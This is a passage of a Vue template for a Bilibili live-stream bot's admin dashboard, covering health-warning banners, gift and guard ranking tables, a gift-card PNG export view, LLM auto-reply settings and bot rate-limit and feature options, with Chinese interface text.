            <div class="font-bold">⚠️ 查不到直播间状态</div>
            <div class="mt-1">
                已经连续失败 <strong>{{ selectedRoom.live_issue.count }}</strong> 次
                <span v-if="selectedRoom.live_issue.age >= 0">，最近一次在 {{ selectedRoom.live_issue.age }} 秒前</span>。
            </div>
            <div class="mt-1">
                机器人靠这个接口判断「有没有开播」，查不到就可能<strong>整场都不去连弹幕</strong> ——
                表现是直播开着但礼物一件不统计、关键词也不回复。
                常见原因：B站 接口临时故障/风控（-352）、本机网络或 DNS 异常。
                一般会自己恢复；持续出现请把房间日志发给我。
            </div>
        </div>

        <!-- 弹幕连接不正常（进程活着、心跳在写，但连接断了/半开） -->
        <div v-if="selectedRoom && selectedRoom.conn_issue"
             class="bg-orange-50 border border-orange-200 rounded-xl p-3 mb-4 text-xs text-orange-800">
            <div class="font-bold">⚠️ 弹幕连接不正常</div>
            <div class="mt-1" v-if="selectedRoom.conn_issue.kind === 'task_dead'">
                收弹幕的后台任务已经停了 —— 现在<strong>不会收到任何弹幕和礼物</strong>，
                统计不会再增加，关键词也不会回复。
            </div>
            <div class="mt-1" v-else>
                已经 <strong>{{ selectedRoom.conn_issue.silent }}</strong> 秒没有收到任何事件
                （B站 的直播间连接会每 30 秒左右推一次心跳包）。
                这种「连接还在但数据不来了」叫半开连接，通常几分钟内会自动重连成功。
            </div>
            <div class="mt-1">
                超过十分钟一直这样，点一下「重启」；反复出现请把房间日志发给我。
            </div>
        </div>

        <!-- 后台功能停摆提示（进程/心跳都正常，但某项功能已经不工作） -->
        <div v-if="selectedRoom && selectedRoom.bg_dead && selectedRoom.bg_dead.length"
             class="bg-orange-50 border border-orange-200 rounded-xl p-3 mb-4 text-xs text-orange-800">
            <div class="font-bold">⚠️ 部分后台功能反复崩溃，已停止自动重建</div>
            <div class="mt-1 break-all">
                已停摆：{{ selectedRoom.bg_dead.map(bgDeadLabel).join('、') }}
            </div>
            <div class="mt-1" v-if="selectedRoom.bg_dead.includes('_message_worker')">
                <div><strong>「发消息」停摆 = 机器人不会再说任何话</strong></div>
                <div>感谢、关键词回复、签到、定时消息全部失效，但进程和统计都还正常，很容易误以为「机器人没坏」。</div>
            </div>
            <div class="mt-1">
                请重启房间；反复出现时到「日志」里搜「后台任务」，那里有具体异常。
            </div>
        </div>
        <div v-else-if="selectedRoom && selectedRoom.bg_restarts > 0"
             class="bg-yellow-50 border border-yellow-200 rounded-xl p-3 mb-4 text-xs text-yellow-800">
            <div>ℹ️ 后台任务崩溃后已被自动重建 <strong>{{ selectedRoom.bg_restarts }}</strong> 次。</div>
            <div class="mt-1">
                机器人自己能恢复，但「偶尔不回话/漏几条弹幕」往往就是这个来源。
                反复出现请到「日志」里搜「后台任务」看具体异常。
            </div>
        </div>

        <!-- 异常退出提示（自动守护已恢复 / 或已暂停自动重启） -->
        <div v-if="selectedRoom && selectedRoom.recent_crash"
             class="border rounded-xl p-3 mb-4 text-xs"
             :class="selectedRoom.crash_info?.paused ? 'bg-red-50 border-red-200 text-red-700' : 'bg-yellow-50 border-yellow-200 text-yellow-800'">
            <template v-if="selectedRoom.crash_info?.paused">
                <div>⚠️ 机器人异常退出，且<strong>连续崩溃太频繁，守护进程已暂停自动重启</strong>。</div>
                <div class="mt-1 break-all">原因：{{ selectedRoom.crash_info?.reason }}</div>
                <div class="mt-1" v-if="selectedRoom.crash_info?.retry_at">
                    下次自动重试：{{ fmtDateTime(selectedRoom.crash_info.retry_at, true) }}
                </div>
                <div class="mt-1">急着恢复可以点上面的「保存并重启」；如果反复出现，请把上面这段原因发给我。</div>
            </template>
            <template v-else>
                ⚠️ 机器人刚刚异常退出（{{ selectedRoom.crash_info?.reason }}<span v-if="selectedRoom.crash_info?.exit_code !== null && selectedRoom.crash_info?.exit_code !== undefined">，退出码 {{ selectedRoom.crash_info.exit_code }}</span>），守护进程已自动重启。
            </template>
        </div>

        <!-- 房间信息头（手机竖排，避免标题被按钮挤成竖排文字） -->
        <div class="bg-white p-4 rounded-xl shadow-sm mb-4 flex flex-col sm:flex-row sm:items-center sm:justify-between gap-3">
            <div class="min-w-0">
                <h2 class="text-lg font-bold flex items-center flex-wrap gap-1">
                    📺
                    <template v-if="editingRoomName">
                        <input type="text" v-model="roomNameEdit" class="border p-1 rounded text-sm w-32 sm:w-40" @keyup.enter="saveRoomName" @keyup.escape="editingRoomName=false">
                        <button @click="saveRoomName" class="text-blue-500 text-xs px-2 py-1">保存</button>
                        <button @click="editingRoomName=false" class="text-gray-400 text-xs px-2 py-1">取消</button>
                    </template>
                    <template v-else>
                        <span class="break-all">{{ selectedRoom.room_name || ('房间 #'+selectedRoom.room_id) }}</span>
                        <button v-show="userRole === 'admin'" @click="startEditRoomName" class="text-gray-400 hover:text-blue-500 text-sm px-1.5 py-1" title="改房间名">✏️</button>
                    </template>
                </h2>
                <div class="text-xs text-gray-500 mt-1 break-all">
                    主播 UID: {{ selectedRoom.anchor_uid }}
                    | 状态:
                    <!--
                      **详情页是用户排查时唯一盯着的页面，而它一直只显示
                      「🟢 运行中」** —— status_note（等待重新登录 / 心跳停了 /
                      连接不正常 / 部分功能停摆）只在房间列表的卡片上渲染过。
                      于是用户点进房间想看看为什么统计是 0，看到的是一个
                      毫无问题的绿点。有 note 时用它取代那句笼统的「运行中」。
                    -->
                    <span v-if="selectedRoom.status === 'running' && selectedRoom.status_note"
                          class="px-2 py-0.5 rounded bg-orange-100 text-orange-700">{{ selectedRoom.status_note }}</span>
                    <span v-else>{{ selectedRoom.status === 'running' ? '🟢 运行中' : '⏹️ 已停止' }}</span>
                </div>
            </div>
            <div class="flex items-center gap-2 flex-wrap shrink-0" v-show="userRole === 'admin'">
                <span class="text-xs text-gray-500 whitespace-nowrap">B站账号:</span>
                <select v-model="selectedRoomAccount" class="border p-1.5 rounded text-sm flex-1 sm:flex-none min-w-0 max-w-[150px] sm:max-w-none">
                    <option value="">不关联</option>
                    <option v-for="a in accounts" :key="a.uid" :value="a.uid">{{ a.nickname || 'UID:'+a.uid }}</option>
                </select>
                <button @click="assignAccountToRoom" class="bg-blue-500 hover:bg-blue-600 text-white px-3 py-2 sm:py-1 rounded text-xs whitespace-nowrap">保存</button>
                <button @click="assignAccountAndRestart" class="bg-green-600 hover:bg-green-700 text-white px-3 py-2 sm:py-1 rounded text-xs whitespace-nowrap" :disabled="accountRestarting">{{ accountRestarting ? '重启中...' : '保存并重启' }}</button>
                <span v-if="accountAssignMsg" class="text-xs" :class="accountAssignOk ? 'text-green-600' : 'text-red-500'">{{ accountAssignMsg }}</span>
            </div>
        </div>

        <!-- 子导航：手机横向滚动，不折成竖排文字 -->
        <div class="flex gap-1 mb-4 text-sm bg-white rounded-xl shadow-sm p-1 overflow-x-auto no-scrollbar">
            <button v-for="st in roomSubTabs" :key="st.key"
                    @click="selectRoomSubTab(st.key)"
                    class="px-3 sm:px-4 py-2 rounded-lg transition whitespace-nowrap shrink-0"
                    :class="roomSubTab === st.key ? 'bg-blue-500 text-white' : 'text-gray-600 hover:bg-gray-100'">
                {{ st.label }}
            </button>
        </div>

        <!-- 送礼排行 -->
        <div v-if="roomSubTab==='ranking'" class="grid grid-cols-1 gap-6">
            <div class="bg-white p-4 sm:p-6 rounded-xl shadow-sm">
                <div class="grid grid-cols-2 sm:flex sm:flex-wrap gap-2 mb-3">
                    <input type="date" v-model="rStart" class="border p-2 rounded text-sm w-full sm:flex-1 sm:min-w-0">
                    <input type="date" v-model="rEnd"   class="border p-2 rounded text-sm w-full sm:flex-1 sm:min-w-0">
                    <select v-model="rType" class="border p-2 rounded text-sm w-full sm:w-auto">
                        <option value="all">全部</option>
                        <option value="gift">一般礼物</option>
                        <option value="blindbox">盲盒</option>
                    </select>
                    <button @click="loadRanking" class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm w-full sm:w-auto">查询</button>
                    <!-- 默认区间是「今天」，当天没收到礼物就会显示「暂无数据」，
                         极容易被当成「统计坏了」。给一个显式的「全部时间」入口。 -->
                    <button @click="loadRankingAllTime" class="bg-gray-100 hover:bg-gray-200 text-gray-700 px-4 py-2 rounded text-sm w-full sm:w-auto whitespace-nowrap">全部时间</button>
                </div>
                <div v-if="errRanking" class="text-red-500 text-sm mb-2">{{ errRanking }}</div>
                <div class="overflow-y-auto max-h-[520px]" v-if="ranking.length">
                    <div class="overflow-x-auto">
                    <table class="w-full text-xs sm:text-sm">
                        <thead><tr class="bg-gray-50 sticky top-0"><th class="p-2 text-left">#</th><th class="p-2 text-left">用户</th><th class="p-2 text-right">价值(元)</th><th class="p-2 text-right">利润(元)</th></tr></thead>
                        <tbody>
                            <tr v-for="(u,i) in ranking" :key="u.uid"
                                class="border-t hover:bg-blue-50 cursor-pointer transition"
                                @click="gotoExport(u.uid, u.uname)">
                                <td class="p-2">{{ i+1 }}</td>
                                <td class="p-2">{{ u.uname }}</td>
                                <td class="p-2 text-right">{{ Number(u.total_val).toFixed(1) }}</td>
                                <td class="p-2 text-right" :class="Number(u.total_profit)>=0?'text-red-500':'text-green-500'">{{ Number(u.total_profit).toFixed(1) }}</td>
                            </tr>
                        </tbody>
                    </table>
                    </div>
                </div>
                <div v-else-if="!errRanking" class="text-gray-400 text-center py-8">暂无数据</div>
            </div>
            <div class="bg-white p-4 rounded-xl shadow-sm flex flex-col min-h-[300px]">
                <canvas id="chartRank" class="flex-1 min-h-0"></canvas>
            </div>

            <!-- 大航海（上舰）记录 -->
            <div class="bg-white p-4 sm:p-6 rounded-xl shadow-sm">
                <div class="flex items-center justify-between mb-3 flex-wrap gap-2">
                    <h3 class="font-bold text-sm">🚢 上舰记录
                        <span v-if="guardTotals" class="font-normal text-xs text-gray-400 ml-1">
                            共 {{ guardTotals.count }} 次 · 舰长 {{ guardTotals.captain }} / 提督 {{ guardTotals.commander }} / 总督 {{ guardTotals.governor }}
                            · 价值 {{ guardTotals.value }} 电池
                        </span>
                    </h3>
                    <button @click="loadGuards" class="text-xs text-blue-500 hover:underline">刷新</button>
                </div>
                <div v-if="guardItems.length" class="overflow-y-auto max-h-[360px]">
                    <table class="w-full text-xs sm:text-sm">
                        <thead><tr class="bg-gray-50 sticky top-0">
                            <th class="p-2 text-left">时间</th><th class="p-2 text-left">用户</th>
                            <th class="p-2 text-left">等级</th><th class="p-2 text-right">月数</th>
                            <th class="p-2 text-right">价值(电池)</th>
                        </tr></thead>
                        <tbody>
                            <tr v-for="g in guardItems" :key="g.uid + '-' + g.start_time" class="border-t">
                                <td class="p-2 text-gray-500 whitespace-nowrap">{{ fmtGuardTime(g.ts) }}</td>
                                <td class="p-2">{{ g.uname }}</td>
                                <td class="p-2">
                                    <span class="px-1.5 py-0.5 rounded text-[10px] font-bold"
                                          :class="g.guard_level === 1 ? 'bg-amber-100 text-amber-700'
                                                : g.guard_level === 2 ? 'bg-purple-100 text-purple-700'
                                                : 'bg-blue-100 text-blue-700'">{{ g.guard_name || '大航海' }}</span>
                                </td>
                                <td class="p-2 text-right">{{ g.months }}</td>
                                <td class="p-2 text-right">{{ g.value }}</td>
                            </tr>
                        </tbody>
                    </table>
                </div>
                <div v-else class="text-gray-400 text-center py-6 text-xs">
                    还没有上舰记录（开通后会出现在这里）
                </div>
            </div>
        </div>

        <!-- 精美导出 -->
        <div v-if="roomSubTab==='export'" class="flex flex-col items-center w-full">
            <!-- 模式切换 -->
            <div class="bg-white p-4 rounded-xl shadow-sm w-full max-w-3xl mb-4 space-y-3">
                <div class="flex flex-wrap gap-3 items-end">
                    <label class="text-xs text-gray-500 flex items-center gap-1.5 h-[38px]">
                        <input type="checkbox" v-model="eModeAll" @change="onModeChange" class="w-4 h-4">
                        <span>所有人</span>
                    </label>
                    <label class="text-xs text-gray-500 flex-[2] min-w-[100px]">
                        <span :class="eModeAll ? 'text-gray-300' : ''">UID</span>
                        <input type="number" v-model.number="eUid" :disabled="eModeAll"
                               class="border p-2 rounded w-full text-sm mt-0.5"
                               :class="eModeAll ? 'bg-gray-100 text-gray-300' : ''"
                               @input="onUidInput">
                    </label>
                    <label class="text-xs text-gray-500 flex-[2] min-w-[140px]">
                        日期
                        <div class="relative">
                            <input type="text" readonly :value="eDateLabel" placeholder="点击选择日期"
                                   class="border p-2 rounded w-full text-sm mt-0.5 cursor-pointer bg-white"
                                   @click="showCalendar = !showCalendar">
                            <div v-if="showCalendar" @click.stop class="absolute top-full left-0 mt-1 bg-white border rounded-xl shadow-lg z-50 p-3 w-[320px]">
                                <div class="flex justify-between items-center mb-2">
                                    <button @click="calStepMonth(-1)" type="button" class="px-2 py-1 hover:bg-gray-100 rounded text-sm">&lt;</button>
                                    <span class="text-sm font-bold">{{ calYear }}年{{ calMonth+1 }}月</span>
                                    <button @click="calStepMonth(1)" type="button" class="px-2 py-1 hover:bg-gray-100 rounded text-sm">&gt;</button>
                                </div>
                                <div class="flex gap-1 mb-2">
                                    <button @click="selectAllDatesInRange" type="button" class="text-[10px] px-2 py-1 bg-blue-50 text-blue-600 rounded hover:bg-blue-100">全选当月</button>
                                    <button @click="clearSelectedDates" type="button" class="text-[10px] px-2 py-1 bg-gray-50 text-gray-500 rounded hover:bg-gray-100">清除</button>
                                    <button v-if="eSelectedDates.length>=1" @click="applyMultiDateExport" type="button" class="text-[10px] px-2 py-1 bg-green-50 text-green-600 rounded hover:bg-green-100 font-semibold ml-auto">
                                        确定（{{ eSelectedDates.length }}天）
                                    </button>
                                </div>
                                <div class="grid grid-cols-7 gap-1 text-center text-xs mb-1">
                                    <div class="text-gray-400 font-medium">日</div>
                                    <div class="text-gray-400 font-medium">一</div>
                                    <div class="text-gray-400 font-medium">二</div>
                                    <div class="text-gray-400 font-medium">三</div>
                                    <div class="text-gray-400 font-medium">四</div>
                                    <div class="text-gray-400 font-medium">五</div>
                                    <div class="text-gray-400 font-medium">六</div>
                                </div>
                                <div class="grid grid-cols-7 gap-1">
                                    <template v-for="(day,i) in calDays" :key="i">
                                        <div v-if="!day" class="h-8"></div>
                                        <button v-else type="button"
                                                :disabled="!day.hasData"
                                                @click="toggleDate(day.ymd)"
                                                class="h-8 rounded text-xs transition relative"
                                                :class="day.hasData
                                                    ? (eSelectedSet.has(day.ymd) ? 'bg-blue-500 text-white' : 'bg-blue-100 text-blue-700 hover:bg-blue-200 cursor-pointer')
                                                    : 'text-gray-300 cursor-not-allowed'">
                                            {{ day.d }}
                                        </button>
                                    </template>
                                </div>
                                <div class="text-[10px] text-gray-400 mt-2 text-center">蓝色 = 有数据，深蓝 = 已选中</div>
                            </div>
                        </div>
                    </label>
                    <select v-model="eType" class="border p-2 rounded text-sm h-[38px]">
                        <option value="all">全部</option>
                        <option value="gift">仅一般礼物</option>
                        <option value="blindbox">仅盲盒</option>
                    </select>
                    <label class="text-xs text-gray-500">
                        排序
                        <select @change="onSortChange($event)" class="border p-2 rounded text-sm h-[34px] mt-0.5">
                            <option value="uname">按用户</option>
                            <option value="value">按价值</option>
                            <option value="ts" :disabled="eMergeGifts">按时间</option>
                        </select>
                    </label>
                    <button @click="loadExport()" :disabled="loadingExport"
                            class="bg-green-500 hover:bg-green-600 disabled:bg-green-300 text-white px-5 py-2 rounded text-sm h-[38px] transition">
                        {{ loadingExport ? '⏳ 加载中...' : '生成' }}</button>
                </div>
                <div class="flex flex-wrap gap-4 items-end">
                    <label class="text-xs text-gray-500 flex items-center gap-1.5 h-[38px]">
                        <input type="checkbox" v-model="eMergeGifts" class="w-4 h-4">
                        <span>合并相同礼物</span>
                    </label>
                    <label class="text-xs text-gray-500">每列行数
                        <input type="number" v-model.number="ePerCol" min="1" max="50" class="border p-2 rounded text-sm mt-0.5 w-20">
                    </label>
                    <label class="text-xs text-gray-500 flex-1 min-w-[200px]">
                        单列宽度 <span class="text-sm font-mono ml-1">{{ eColWidth }}px</span>
                        <input type="range" v-model.number="eColWidth" min="200" max="600" step="10" class="w-full mt-1">
                    </label>
                </div>
            </div>
            <div v-if="errExport" class="text-red-500 text-sm mb-2">{{ errExport }}</div>

            <div v-if="exportList.length" class="text-center mb-4">
                <button @click="captureExport" :disabled="exporting"
                        class="bg-purple-600 hover:bg-purple-700 disabled:bg-purple-300 text-white px-6 py-2.5 rounded-lg text-sm font-semibold shadow-md transition">
                    {{ exporting ? '⏳ 导出中...' : '📷 导出 PNG' }}
                </button>
                <p class="text-xs text-gray-400 mt-2">所见即所得，完整捕获全部内容（不受滚动/遮挡影响）</p>
            </div>

            <!-- 精美数据展示区（水平可滚动，居中） -->
            <div id="capture" v-if="exportList.length" class="w-full overflow-x-auto">
                <div class="capture-inner">

                <div class="capture-grid" :style="{ minWidth: exportCols.length * (eColWidth + 16) + 'px' }">
                    <div v-for="(col,cidx) in exportCols" :key="cidx" class="capture-col" :style="{ minWidth: eColWidth + 'px', maxWidth: eColWidth + 'px' }">
                        <div v-for="(item,idx2) in col" :key="item.id"
                             class="bili-card"
                             :class="cardBgClass(item.guard_level)">
                            <div class="avatar-wrap">
                                <!-- 舰长头像框 — 仅舰长有 -->
                                <img v-if="item.guard_level === 3"
                                     :src="proxyImg('https://i0.hdslb.com/bfs/live/80f732943cc3367029df65e267960d56736a82ee.png')"
                                     class="frame-img"
                                     @error="$event.target.style.display='none'">
                                <img :src="proxyImg(item.avatar)" class="face"
                                     @error="$event.target.src='data:image/svg+xml,<svg xmlns=%22http://www.w3.org/2000/svg%22 viewBox=%220 0 44 44%22><rect width=%2244%22 height=%2244%22 fill=%22%23ccc%22 rx=%2222%22/></svg>'">
                            </div>
                            <div class="flex-1 min-w-0">
                                <div class="font-bold text-sm truncate">
                                    {{ item.uname }}
                                    <span v-if="item.guard_level" class="inline-block text-[9px] font-bold px-[5px] py-[1px] rounded-full ml-1 align-middle"
                                          :class="guardBadgeClass(item.guard_level)">{{ guardLabel(item.guard_level) }}</span>
                                </div>
                                <div class="flex items-center gap-1.5 mt-0.5 flex-wrap">
                                    <span class="text-xs text-white/80">投喂了 {{ item.gift_name }} × {{ item.gift_num }}</span>
                                    <span class="gift-value" v-if="item.actual_value">¥{{ Number(item.actual_value).toFixed(1) }}</span>
                                    <span class="gift-time" v-if="item.ts && !eMergeGifts">{{ fmtDateTime(item.ts, eSelectedDates.length > 1) }}</span>
                                </div>
                            </div>
                            <img v-if="item.gift_icon" :src="proxyImg(item.gift_icon)" class="gift-icon"
                                 @error="$event.target.style.display='none'">
                        </div>
                    </div>
                </div>
            </div>
        </div>
            <div v-else-if="!errExport" class="text-gray-400 mt-20">输入 UID 和日期后点击"生成"</div>
        </div>

        <!-- AI 回复 -->
        <div v-if="roomSubTab==='llm'" class="max-w-full sm:max-w-2xl mx-auto">
            <div class="bg-white p-4 sm:p-6 rounded-xl shadow-sm space-y-4">
                <h2 class="text-lg font-bold">🤖 AI 回复设置</h2>
                <p class="text-xs text-gray-400 mb-2">用户发送 <code class="bg-gray-100 px-1 rounded">#{{ llmWakeWord || 'ayabot' }} &lt;聊天内容&gt;</code> 时调用 LLM API 自动回复。</p>
                <div class="flex flex-wrap gap-1 mb-3 text-xs">
                    <span class="text-gray-500 mr-1">当前触发模式：</span>
                    <span class="bg-blue-50 px-2 py-0.5 rounded">#唤醒词</span>
                    <span v-if="roomConfig?.features?.llm_bare_trigger" class="bg-green-50 px-2 py-0.5 rounded">唤醒词开头</span>
                    <span v-if="roomConfig?.features?.llm_bare_trigger && roomConfig?.features?.llm_keyword_trigger" class="bg-purple-50 px-2 py-0.5 rounded">含唤醒词触发</span>
                    <span v-if="!roomConfig?.features?.llm_bare_trigger && !roomConfig?.features?.llm_keyword_trigger" class="text-gray-400">仅 #唤醒词</span>
                </div>

                <label class="flex items-center gap-2 text-sm">
                    <input type="checkbox" v-model="llmEnabled" class="w-4 h-4">
                    启用 AI 回复
                </label>

                <div class="grid grid-cols-1 sm:grid-cols-2 gap-4">
                    <label class="text-xs text-gray-500">接口格式
                        <select v-model="llmProvider" class="border p-2 rounded w-full text-sm mt-1">
                            <option value="openai">OpenAI 格式</option>
                            <option value="anthropic">Anthropic 格式</option>
                        </select>
                    </label>
                    <label class="text-xs text-gray-500">模型
                        <input type="text" v-model="llmModel" placeholder="gpt-4o-mini" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <label class="text-xs text-gray-500">唤醒词
                        <div class="flex items-center mt-1">
                            <span class="bg-gray-200 px-2 py-[7px] rounded-l text-sm font-mono text-gray-500">#</span>
                            <input type="text" v-model="llmWakeWord" placeholder="ayabot" class="border p-2 rounded-r w-full text-sm flex-1">
                        </div>
                        <span class="text-xs text-gray-400">用户发送 <code>#{{ llmWakeWord || 'ayabot' }} &lt;聊天内容&gt;</code> 触发</span>
                    </label>
                    <label class="text-xs text-gray-500">温度 (temperature)
                        <input type="number" v-model="llmTemp" step="0.1" min="0" max="2" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <label class="text-xs text-gray-500">Top P
                        <input type="number" v-model="llmTopP" step="0.05" min="0" max="1" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <label class="text-xs text-gray-500">最大 Token
                        <input type="number" v-model.number="llmMaxTokens" min="1" max="2000" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                </div>

                <label class="text-xs text-gray-500">API Key
                    <input type="password" v-model="llmApiKey" placeholder="sk-..." class="border p-2 rounded w-full text-sm mt-1">
                </label>

                <!-- 没有 API Key 也能用：魔搭每日免费额度（默认就显示，别让人以为必须先买 Key） -->
                <div class="rounded-lg border border-amber-200 bg-amber-50 p-3 text-[11px] leading-relaxed text-amber-900">
                    <div class="flex items-start gap-1.5">
                        <span class="shrink-0">💡</span>
                        <div class="flex-1 min-w-0">
                            <div class="font-semibold">没有 API Key？可以用魔搭 ModelScope 的每日免费额度</div>
                            <div class="mt-1 text-amber-800">
                                手机号注册即送 <b>2000 次/天</b> 的 API 调用（部分模型 500 次/天），
                                直播聊天机器人日常够用，超出后才会开始计费。
                            </div>
                            <div class="mt-2 flex flex-wrap items-center gap-1.5">
                                <button type="button" @click="applyModelScope"
                                        class="px-2 py-1 rounded bg-amber-500 hover:bg-amber-600 text-white font-medium cursor-pointer">
                                    一键填入魔搭配置
                                </button>
                                <a href="https://modelscope.cn/my/myaccesstoken" target="_blank"
                                   class="px-2 py-1 rounded bg-white border border-amber-300 hover:bg-amber-100">
                                    去领 API Key ↗
                                </a>
                                <span class="text-amber-700">（Base URL 我帮你填好，你只要粘贴 Key）</span>
                            </div>
                            <div v-if="msPicked" class="mt-1.5 text-emerald-700">
                                已填好接口格式和 Base URL（模型名保留你原来的；没填过的话我给的是 Qwen/Qwen2.5-7B-Instruct）。
                                把领到的 Key 粘到上面的输入框，再点下面的「保存」。
                            </div>
                            <div class="mt-2">
                                <span class="text-amber-700 cursor-pointer hover:underline"
                                      @click="showMsTip = !showMsTip">
                                    {{ showMsTip ? '收起详细说明 ▴' : '详细说明（Base URL / 模型名 / 其他免费额度）▾' }}
                                </span>
                            </div>
                            <div v-if="showMsTip" class="mt-1.5 space-y-0.5 text-amber-800">
                                <div>Base URL：<code class="bg-white px-1 rounded">https://api-inference.modelscope.cn/v1</code></div>
                                <div>模型名：填魔搭的模型 ID，例如 <code class="bg-white px-1 rounded">Qwen/Qwen2.5-7B-Instruct</code></div>
                                <div>接口格式保持 <b>OpenAI 格式</b>；Anthropic 格式魔搭用不了。</div>
                                <div class="pt-1 text-amber-700">
                                    其他可选：智谱 GLM-4-Flash（免费）、硅基流动、DeepSeek（按量计费很便宜）。
                                    额度与规则以各家官网为准。
                                </div>
                            </div>
                        </div>
                    </div>
                </div>

                <label class="text-xs text-gray-500">Base URL
                    <input type="url" v-model="llmBaseUrl" placeholder="https://api.openai.com/v1" class="border p-2 rounded w-full text-sm mt-1">
                </label>

                <label class="text-xs text-gray-500">人设（System Prompt）
                    <textarea v-model="llmPrompt" rows="3" class="border p-2 rounded w-full text-sm mt-1" placeholder="你是ayabot，一个可爱温柔的虚拟主播助手。所有回复必须控制在40字以内。"></textarea>
                </label>

                <hr class="my-2">
                <h3 class="text-sm font-bold">🧠 对话上下文</h3>

                <label class="flex items-center gap-2 text-sm">
                    <input type="checkbox" v-model="ctxEnabled" class="w-4 h-4">
                    开启上下文记忆
                </label>

                <div v-if="ctxEnabled" class="grid grid-cols-1 sm:grid-cols-2 gap-4">
                    <label class="text-xs text-gray-500">隔离方式
                        <select v-model="ctxMode" class="border p-2 rounded w-full text-sm mt-1">
                            <option value="isolated">按用户隔离</option>
                            <option value="merged">所有用户合并</option>
                        </select>
                    </label>
                    <label class="text-xs text-gray-500">记录内容
                        <select v-model="ctxContent" class="border p-2 rounded w-full text-sm mt-1">
                            <option value="llm_only">仅 #{{ llmWakeWord }} 对话</option>
                            <option value="all">所有弹幕消息</option>
                        </select>
                    </label>
                </div>

                <label v-if="ctxEnabled" class="text-xs text-gray-500">保留条数
                    <input type="number" v-model.number="ctxMaxMsg" min="1" max="50" class="border p-2 rounded w-full text-sm mt-1">
                </label>

                <div class="flex items-center gap-4 flex-wrap">
                    <button @click="saveLlmConfig" class="bg-blue-500 hover:bg-blue-600 text-white px-6 py-2 rounded text-sm">保存</button>
                    <button @click="downloadJson('/api/llm_config/export', 'llm_config.json')" class="bg-green-500 hover:bg-green-600 text-white px-3 py-2 rounded text-sm text-xs">📤 导出</button>
                    <button @click="importJsonFile('选择 AI 配置 JSON','/api/llm_config/import', afterImportLlm)" class="bg-orange-500 hover:bg-orange-600 text-white px-3 py-2 rounded text-sm text-xs">📥 导入</button>
                    <span v-if="llmSaveMsg" class="text-sm" :class="llmSaveOk ? 'text-green-600' : 'text-red-500'">{{ llmSaveMsg }}</span>
                    <span v-if="llmSaveOk" class="text-xs text-green-600">✅ 即时生效，无需重启</span>
                    <select v-model="applyLlmTemplate" class="border p-1 rounded text-xs">
                        <option value="">套用AI模板...</option>
                        <option v-for="t in llmTemplates" :key="t.name" :value="t.name">{{ t.name }}</option>
                    </select>
                    <button v-if="applyLlmTemplate" @click="applyTemplateToLlm" class="bg-purple-500 hover:bg-purple-600 text-white px-3 py-1.5 rounded text-xs">应用</button>
                </div>

                <hr class="my-2">
                <h3 class="text-sm font-bold">测试</h3>
                <div class="flex gap-2">
                    <input type="text" v-model="llmTestText" placeholder="输入测试消息" class="border p-2 rounded flex-1 text-sm"
                           @keyup.enter="testLlm">
                    <button @click="testLlm" class="bg-green-500 hover:bg-green-600 text-white px-4 py-2 rounded text-sm">测试</button>
                </div>
                <div v-if="llmTestResp" class="text-sm bg-gray-50 p-3 rounded">{{ llmTestResp }}</div>
            </div>
        </div>

        <!-- 机器人配置 -->
        <div v-if="roomSubTab==='config'" class="max-w-full sm:max-w-2xl mx-auto">
            <div v-if="roomConfig" class="bg-white p-4 sm:p-6 rounded-xl shadow-sm space-y-4">
                <h2 class="text-lg font-bold">⚙️ 机器人配置</h2>
                <p class="text-xs text-gray-500">配置保存后需重启对应房间服务才能生效。</p>

                <div class="grid grid-cols-1 sm:grid-cols-2 gap-4">
                    <label class="text-xs text-gray-500">主播 UID
                        <input type="number" v-model.number="roomConfig.anchor_uid" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                </div>

                <hr>
                <h3 class="text-sm font-bold cursor-pointer select-none hover:text-blue-600" @click="toggleSection('rateLimit')">
                    <span v-if="configSections.rateLimit">▼</span><span v-else>▶</span> 🚦 限流 / 冷却
                </h3>
                <div v-show="configSections.rateLimit" class="grid grid-cols-1 sm:grid-cols-2 gap-4">
                    <label class="text-xs text-gray-500">欢迎同用户间隔（秒）
                        <input type="number" v-model.number="roomConfig.cooldown.welcome_user_seconds" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <label class="text-xs text-gray-500">感谢同用户间隔（秒）
                        <input type="number" v-model.number="roomConfig.cooldown.thanks_user_seconds" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <label class="text-xs text-gray-500">弹幕发送间隔(秒)
                        <input type="number" v-model="roomConfig.rate_limit.send_interval_seconds" step="0.1" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <label class="text-xs text-gray-500">重试次数
                        <input type="number" v-model.number="roomConfig.rate_limit.retry_count" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <label class="text-xs text-gray-500">队列上限
                        <input type="number" v-model.number="roomConfig.rate_limit.max_queue_size" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <label class="text-xs text-gray-500">回复延迟(秒)
                        <input type="number" v-model="roomConfig.rate_limit.reply_delay_seconds" step="0.1" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <label class="text-xs text-gray-500">单条弹幕上限(字)
                        <input type="number" v-model.number="roomConfig.rate_limit.max_text_len" class="border p-2 rounded w-full text-sm mt-1">
                        <span class="text-[11px] text-gray-400">B站普通账号只能发 20 字（2024-03 已取消 30 字特权），设得过大时超长回复会发送失败。大航海账号可试 30。</span>
                    </label>
                </div>

                <hr>
                <h3 class="text-sm font-bold cursor-pointer select-none hover:text-blue-600" @click="toggleSection('features')">
                    <span v-if="configSections.features">▼</span><span v-else>▶</span> 🎛️ 功能开关
                </h3>
                <div v-show="configSections.features">
                <div class="grid grid-cols-1 sm:grid-cols-2 gap-2 text-sm">
                    <label class="flex items-center gap-2"><input type="checkbox" v-model="roomConfig.features.welcome_enabled" class="w-4 h-4"> 欢迎</label>
                    <label class="flex items-center gap-2"><input type="checkbox" v-model="roomConfig.features.thanks_enabled" class="w-4 h-4"> 感谢</label>

                    <label class="flex items-center gap-2"><input type="checkbox" v-model="roomConfig.features.blindbox_enabled" class="w-4 h-4"> 盲盒统计</label>
                    <label class="flex items-center gap-2"><input type="checkbox" v-model="roomConfig.features.guard_thanks_enabled" class="w-4 h-4"> 大航海感谢</label>
